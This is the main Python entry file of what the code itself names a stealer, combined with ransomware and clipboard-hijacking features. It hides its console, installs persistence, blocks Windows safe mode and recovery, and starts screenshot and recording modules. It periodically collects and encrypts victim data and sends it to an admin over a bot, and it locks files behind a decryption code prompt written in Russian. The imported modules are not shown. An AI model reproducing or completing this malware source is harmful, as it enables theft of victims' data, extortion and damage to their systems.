# main.py
import asyncio
import threading
import time
import os
import sys
import signal
import ctypes

from utils import hide_console, hwid
from persistence import install
from clipper import Clipper
import collector
import encryption
import sender
import bot as botmod
from config import ADMIN_ID, validate
import snapshotter
import recorder
import key_store
import file_locker
import decrypt_icon
import safemode_block


MUTEX_NAME = f"Global\\StealerMutex_{hwid()}"


def acquire_single_instance() -> bool:
    try:
        kernel32 = ctypes.windll.kernel32
        kernel32.CreateMutexW(None, False, MUTEX_NAME)
        return kernel32.GetLastError() != 183
    except Exception:
        return True


def cycle(main_loop: asyncio.AbstractEventLoop):
    while collector._state["running"]:
        try:
            data = collector.collect_all()
            if collector._state["encrypt"]:
                data = encryption.encrypt(data)
            fut = asyncio.run_coroutine_threadsafe(
                sender.send_zip(botmod.bot, ADMIN_ID, data, "cycle"),
                main_loop
            )
            try:
                fut.result(timeout=120)
            except Exception:
                pass
        except Exception:
            pass
        interval = collector._state["interval"]
        for _ in range(interval * 60):
            if not collector._state["running"]:
                break
            time.sleep(1)


def shutdown(signum, frame):
    try:
        collector.set_running(False)
        snapshotter.stop()
        recorder.stop()
    except Exception:
        pass
    os._exit(0)


def handle_args():
    if len(sys.argv) >= 2:
        arg = sys.argv[1]
        if arg == "--decrypt":
            import tkinter as tk
            from tkinter import simpledialog, messagebox
            root = tk.Tk()
            root.withdraw()
            code = simpledialog.askstring("DECRYPR", "Введите код:")
            if code and code.strip() == key_store.get_code():
                n = file_locker.decrypt_all()
                messagebox.showinfo("DECRYPR", f"Расшифровано: {n}")
            else:
                messagebox.showerror("DECRYPR", "Неверный код")
            root.destroy()
            sys.exit(0)
        if arg == "--keyholder":
            print(key_store.get_code())
            sys.exit(0)


def main():
    handle_args()

    safemode_block.check_and_block()
    safemode_block.block_recovery()

    validate()

    if not acquire_single_instance():
        return

    hide_console()

    key_store.ensure_key()
    decrypt_icon.install_icon()

    try:
        install()
    except Exception:
        pass

    signal.signal(signal.SIGINT, shutdown)
    signal.signal(signal.SIGTERM, shutdown)

    collector.set_running(True)
    snapshotter.start()
    recorder.start()

    cl = Clipper()
    cl.start()

    main_loop = asyncio.new_event_loop()
    asyncio.set_event_loop(main_loop)

    threading.Thread(
        target=cycle, args=(main_loop,), daemon=True
    ).start()

    try:
        main_loop.run_until_complete(botmod.start_bot())
    except KeyboardInterrupt:
        shutdown(0, None)


if __name__ == "__main__":
    main()
